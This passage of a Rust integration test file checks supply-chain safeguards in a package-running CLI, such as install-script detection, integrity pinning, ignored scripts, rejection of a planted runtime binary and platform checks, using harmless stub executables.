    let fake_bin = tempfile::tempdir().unwrap();
    let npm = fake_bin.path().join("npm");
    std::fs::write(&npm, "#!/bin/sh\nexit 0\n").unwrap();
    std::fs::set_permissions(&npm, std::fs::Permissions::from_mode(0o755)).unwrap();
    let mut command = gitx();

    command
        .env("GITX_CACHE_DIR", cache.path())
        .env("PATH", fake_bin.path())
        .args(["exec", "demo@1.2.3", "--backend", "npm", "--preview"])
        .assert()
        .success()
        .stderr(predicate::str::contains("Risk: high"))
        .stderr(predicate::str::contains("Policy: deny"));
}

#[cfg(unix)]
#[test]
fn tag_resolution_scans_the_full_version_document() {
    use std::os::unix::fs::PermissionsExt;

    // the tarball's own package.json carries the scripts. A package with only
    // a binding.gyp shows no scripts anywhere, just the registry's `gypfile`
    let with_postinstall = demo_tarball(
        "demo",
        "1.0.0",
        &serde_json::json!({"scripts": {"postinstall": "node setup.js"}}),
    );
    let gyp_only = demo_tarball("demo", "2.0.0", &serde_json::json!({}));
    let dist = |version: &str, tarball: &[u8]| {
        serde_json::json!({
            "integrity": sha512_integrity(tarball),
            "tarball": format!("{{registry}}/demo-{version}.tgz"),
        })
    };
    // the abbreviated packument never lists scripts, only the flag
    let abbreviated = serde_json::json!({
        "dist-tags": {"latest": "1.0.0"},
        "versions": {"1.0.0": {"name": "demo", "version": "1.0.0", "hasInstallScript": true, "dist": dist("1.0.0", &with_postinstall)}}
    });
    // the full version document never carries hasInstallScript
    let full = serde_json::json!({
        "name": "demo", "version": "1.0.0", "bin": "cli.js",
        "scripts": {"postinstall": "node setup.js"}, "dist": dist("1.0.0", &with_postinstall)
    });
    let gyp_doc = serde_json::json!({
        "name": "demo", "version": "2.0.0", "bin": "cli.js", "gypfile": true, "dist": dist("2.0.0", &gyp_only)
    });
    let (registry, server) = serve_registry(
        vec![
            ("/demo", abbreviated.to_string().into_bytes()),
            ("/demo/1.0.0", full.to_string().into_bytes()),
            ("/demo-1.0.0.tgz", with_postinstall),
            ("/demo/2.0.0", gyp_doc.to_string().into_bytes()),
            ("/demo-2.0.0.tgz", gyp_only),
        ],
        5,
    );
    let cache = tempfile::tempdir().unwrap();
    let fake_bin = tempfile::tempdir().unwrap();
    let npm = fake_bin.path().join("npm");
    std::fs::write(&npm, "#!/bin/sh\nexit 0\n").unwrap();
    std::fs::set_permissions(&npm, std::fs::Permissions::from_mode(0o755)).unwrap();
    let gitx = |spec: &str| {
        let mut command = gitx();
        command
            .env("GITX_CACHE_DIR", cache.path())
            .env("GITX_NPM_REGISTRY", &registry)
            .env("PATH", fake_bin.path())
            .args(["exec", spec, "--backend", "npm", "--preview"]);
        command
    };

    gitx("demo")
        .assert()
        .success()
        .stderr(predicate::str::contains(
            "`demo@1.0.0` declares install lifecycle scripts: postinstall",
        ));
    gitx("demo@2.0.0")
        .assert()
        .success()
        .stderr(predicate::str::contains(
            "`demo@2.0.0` builds a native addon on install: npm runs `node-gyp rebuild` (gypfile)",
        ));

    assert_eq!(
        server.join().unwrap(),
        [
            "/demo",
            "/demo/1.0.0",
            "/demo-1.0.0.tgz",
            "/demo/2.0.0",
            "/demo-2.0.0.tgz"
        ]
    );
    let cached =
        std::fs::read_to_string(cache.path().join("npm/versions/demo/1.0.0.json")).unwrap();
    assert!(cached.contains("postinstall"), "{cached}");
}

#[cfg(unix)]
#[test]
fn an_integrity_pin_refuses_a_registry_that_now_serves_other_bytes() {
    use std::os::unix::fs::PermissionsExt;

    let swapped = demo_tarball(
        "demo",
        "1.2.3",
        &serde_json::json!({"description": "swapped"}),
    );
    let doc = serde_json::json!({
        "name": "demo", "version": "1.2.3", "bin": "cli.js",
        "dist": {"integrity": sha512_integrity(&swapped), "tarball": "{registry}/demo-1.2.3.tgz"}
    });
    let (registry, server) = serve_registry(vec![("/demo/1.2.3", doc.to_string().into_bytes())], 1);
    let cache = tempfile::tempdir().unwrap();
    let fake_bin = tempfile::tempdir().unwrap();
    let npm = fake_bin.path().join("npm");
    std::fs::write(&npm, "#!/bin/sh\ntouch \"$CAPTURE\"\n").unwrap();
    std::fs::set_permissions(&npm, std::fs::Permissions::from_mode(0o755)).unwrap();
    let capture = cache.path().join("npm-ran");

    gitx()
        .env("GITX_CACHE_DIR", cache.path())
        .env("GITX_NPM_REGISTRY", &registry)
        .env("PATH", fake_bin.path())
        .env("CAPTURE", &capture)
        .args([
            "exec",
            demo_pin().trim_start_matches("npm:"),
            "--backend",
            "npm",
            "--yes",
        ])
        .assert()
        .failure()
        .stderr(predicate::str::contains("but it is pinned to"));

    assert_eq!(server.join().unwrap(), ["/demo/1.2.3"]);
    assert!(!capture.exists());
}

#[cfg(unix)]
#[test]
fn npm_execution_ignores_project_config_and_pins_the_registry() {
    use std::os::unix::fs::PermissionsExt;

    let cache = tempfile::tempdir().unwrap();
    let integrity = seed_cached_package(cache.path(), "demo", "1.2.3");
    seed_cached_package_with(
        cache.path(),
        "hooked",
        "1.0.0",
        &serde_json::json!({"scripts": {"postinstall": "node setup.js"}}),
    );
    let project = tempfile::tempdir().unwrap();
    let fake_bin = tempfile::tempdir().unwrap();
    let capture = project.path().join("captured");
    let npm = fake_bin.path().join("npm");
    std::fs::write(
        &npm,
        "#!/bin/sh\nif [ \"$1\" = --version ]; then echo 12.2.1; exit 0; fi\nif [ \"$1\" = config ]; then printf '%s\\n' \"$FAKE_PREFIX\"; exit 0; fi\nprintf '%s\\n' \"$@\" > \"$CAPTURE\"\n",
    )
    .unwrap();
    std::fs::set_permissions(&npm, std::fs::Permissions::from_mode(0o755)).unwrap();
    let global_prefix = tempfile::tempdir().unwrap();
    let gitx_spec = |spec: &str, cwd: &std::path::Path| {
        let mut command = gitx();
        command
            .current_dir(cwd)
            .env("FAKE_PREFIX", global_prefix.path())
            .env("GITX_CACHE_DIR", cache.path())
            .env("PATH", fake_bin.path())
            .env("CAPTURE", &capture)
            .args(["exec", spec, "--backend", "npm", "--yes"]);
        command
    };
    let gitx = |cwd: &std::path::Path| gitx_spec("demo@1.2.3", cwd);

    gitx(project.path()).assert().success();
    let args = std::fs::read_to_string(&capture).unwrap();
    // the project moves to the user's own global prefix, never the cwd
    let prefix = args
        .lines()
        .find_map(|arg| arg.strip_prefix("--prefix="))
        .expect("npm must get an explicit prefix");
    assert_eq!(std::path::Path::new(prefix), global_prefix.path());
    // npm runs the verified copy, never a registry spec it would fetch again
    let tarball = cache
        .path()
        .join("npm/tarballs")
        .join(format!("sha512-{}.tgz", integrity_hex(&integrity)));
    for expected in [
        "--registry=https://registry.npmjs.org/".to_string(),
        "--ignore-scripts".to_string(),
        format!("--package={}", tarball.display()),
    ] {
        assert!(
            args.lines().any(|arg| arg == expected),
            "{expected} missing from {args}"
        );
    }

    // install scripts are skipped, so a package that needs its own is
    // refused before npm runs at all
    std::fs::remove_file(&capture).unwrap();
    gitx_spec("hooked@1.0.0", project.path())
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "refusing to run hooked@1.0.0 (postinstall) without its install scripts",
        ));
    assert!(!capture.exists());

    // npm puts node_modules/.bin of the cwd and its parents first on the
    // tool's PATH, so a planted runtime there would replace the real one
    let bin = project.path().join("node_modules/.bin");
    std::fs::create_dir_all(&bin).unwrap();
    let ordinary = bin.join("prettier");
    std::fs::write(&ordinary, "#!/bin/sh\n").unwrap();
    std::fs::set_permissions(&ordinary, std::fs::Permissions::from_mode(0o755)).unwrap();
    let nested = project.path().join("packages/app");
    std::fs::create_dir_all(&nested).unwrap();
    gitx(&nested).assert().success();
    std::fs::remove_file(&capture).unwrap();

    let planted = bin.join("node");
    std::fs::write(&planted, "#!/bin/sh\n").unwrap();
    std::fs::set_permissions(&planted, std::fs::Permissions::from_mode(0o755)).unwrap();
    gitx(&nested)
        .assert()
        .failure()
        .stderr(predicate::str::contains(planted.display().to_string()));
    assert!(!capture.exists());
}

#[cfg(unix)]
#[test]
fn pnpm_execution_keeps_dlx_cache_and_store_inside_gitx_cache() {
    use std::os::unix::fs::PermissionsExt;

    let cache = tempfile::tempdir().unwrap();
    let integrity = seed_cached_package(cache.path(), "demo", "1.2.3");
    let fake_bin = tempfile::tempdir().unwrap();
    let capture = tempfile::NamedTempFile::new().unwrap();
    let pnpm = fake_bin.path().join("pnpm");
    std::fs::write(
        &pnpm,
        "#!/bin/sh\n{\n  printf 'cache=%s\\n' \"$pnpm_config_cache_dir\"\n  printf 'store=%s\\n' \"$pnpm_config_store_dir\"\n  printf 'args=%s\\n' \"$*\"\n} > \"$CAPTURE\"\n",
    )
    .unwrap();
    std::fs::set_permissions(&pnpm, std::fs::Permissions::from_mode(0o755)).unwrap();

    gitx()
        .env("GITX_CACHE_DIR", cache.path())
        .env("PATH", fake_bin.path())
        .env("CAPTURE", capture.path())
        .args(["exec", "demo@1.2.3", "--backend", "pnpm", "--yes"])
        .assert()
        .success();

    let backend_cache = cache.path().join("npm/backend-cache");
    let captured = std::fs::read_to_string(capture.path()).unwrap();
    let (cache_line, rest) = captured.split_once('\n').unwrap();
    // the dlx cache is per registry, the content-addressed store is shared
    assert!(
        cache_line.starts_with(&format!(
            "cache={}/",
            backend_cache.join("registries").display()
        )),
        "{cache_line}"
    );
    assert_eq!(
        rest,
        format!(
            "store={}\nargs=--dir {} --config.registry=https://registry.npmjs.org/ --config.ignore-scripts=true dlx {}\n",
            backend_cache.join("pnpm-store").display(),
            backend_cache.join("pnpm-project").display(),
            cache
                .path()
                .join("npm/tarballs")
                .join(format!("sha512-{}.tgz", integrity_hex(&integrity)))
                .display(),
        )
    );
}

#[cfg(all(unix, target_os = "linux"))]
#[test]
fn package_platform_mismatch_is_visible_in_preview_and_blocks_execution() {
    use std::os::unix::fs::PermissionsExt;

    let cache = tempfile::tempdir().unwrap();
    seed_cached_package_with(
        cache.path(),
        "demo",
        "1.2.3",
        &serde_json::json!({"os": ["!linux"]}),
    );

    gitx()
        .env("GITX_CACHE_DIR", cache.path())
        .args(["inspect", "npm:demo@1.2.3", "--format", "json"])
        .assert()
        .success()
        .stdout(predicate::str::contains("\"policyDecision\": \"deny\""))
        .stdout(predicate::str::contains("!linux"));

    let fake_bin = tempfile::tempdir().unwrap();
    let npm = fake_bin.path().join("npm");
    std::fs::write(&npm, "#!/bin/sh\nexit 0\n").unwrap();
    std::fs::set_permissions(&npm, std::fs::Permissions::from_mode(0o755)).unwrap();

    gitx()
        .env("GITX_CACHE_DIR", cache.path())
        .env("PATH", fake_bin.path())
        .args(["exec", "demo@1.2.3", "--backend", "npm", "--preview"])
        .assert()
        .success()
        .stderr(predicate::str::contains("Compatibility: incompatible"))
        .stderr(predicate::str::contains("Policy: deny"));

    gitx()
        .env("GITX_CACHE_DIR", cache.path())
        .env("PATH", fake_bin.path())
        .args(["exec", "demo@1.2.3", "--backend", "npm", "--yes"])
        .assert()
        .failure()
        .stderr(predicate::str::contains(
            "refusing to run package(s) that exclude this host",
        ));
}

#[cfg(unix)]
#[test]
fn free_text_with_line_breaks_and_joiners_runs_and_installs() {
    let repo = tempfile::tempdir().unwrap();
    let manifest = "schema = 1\nname = \"text-tool\"\ndescription = \"\"\"two\nlines \u{1f468}\u{200d}\u{1f469} \u{0645}\u{06cc}\u{200c}\u{062e}\"\"\"\nruntime = \"shell\"\nentry = \"run.sh\"\n[metadata]\nnotes = \"a\\tb\"\n";
    let remote = git_tool_remote(repo.path(), manifest, "run.sh", "echo text-tool ran\n");
    let cache = tempfile::tempdir().unwrap();
    let home = tempfile::tempdir().unwrap();
    let gitx = |args: &[&str]| {
        let mut command = gitx();
        command
            .env("GITX_CACHE_DIR", cache.path())
            .env("GITX_HOME", home.path())
            .args(args);
        command
    };

    gitx(&[
        "run",
        &repo.path().join("work").display().to_string(),
        "--yes",
    ])
    .assert()
    .success()
    .stdout(predicate::str::contains("text-tool ran"));
    gitx(&["install", &format!("{remote}@main"), "--yes"])
        .assert()
        .success();
    gitx(&[
        "search",
        "text-tool",
        "--source",
        "installed",
        "--details",
        "1",
    ])
    .assert()
    .success()
    .stdout(predicate::str::contains("two lines \u{1f468}\u{1f469}"));
}

#[cfg(unix)]
#[test]
fn tool_exit_code_is_preserved() {
    let temp = tempfile::tempdir().unwrap();
    std::fs::write(
        temp.path().join("gitx.toml"),
        "schema = 1\nname = \"exit-test\"\nruntime = \"shell\"\nentry = \"exit.sh\"\n",
    )
    .unwrap();
    std::fs::write(temp.path().join("exit.sh"), "exit 42\n").unwrap();
    let mut command = gitx();

    command
        .args(["run", temp.path().to_str().unwrap(), "--yes"])
        .assert()
        .code(42)
        .stderr(predicate::str::contains("exited with status 42"));
}
